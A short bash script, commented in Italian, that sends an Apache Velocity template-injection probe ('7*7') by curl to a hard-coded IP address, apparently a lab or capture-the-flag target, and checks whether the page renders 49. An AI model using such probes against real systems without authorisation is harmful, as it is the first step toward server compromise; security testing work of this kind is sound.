#!/bin/bash
# Conferma SSTI Apache Velocity: deve stampare 49 nell'h2
TARGET="${TARGET:-http://154.57.164.82:30146}"
PAYLOAD='#set($run=7*7)$run'

echo "[*] Payload Velocity di conferma: ${PAYLOAD}"
echo "-----------------------------------"
curl -sk "${TARGET}/" --data-urlencode "text=${PAYLOAD}" | grep -o '<h2 class="fire">.*</h2>'
echo "-----------------------------------"
echo "[*] Se vedi 49 -> SSTI Velocity confermata."
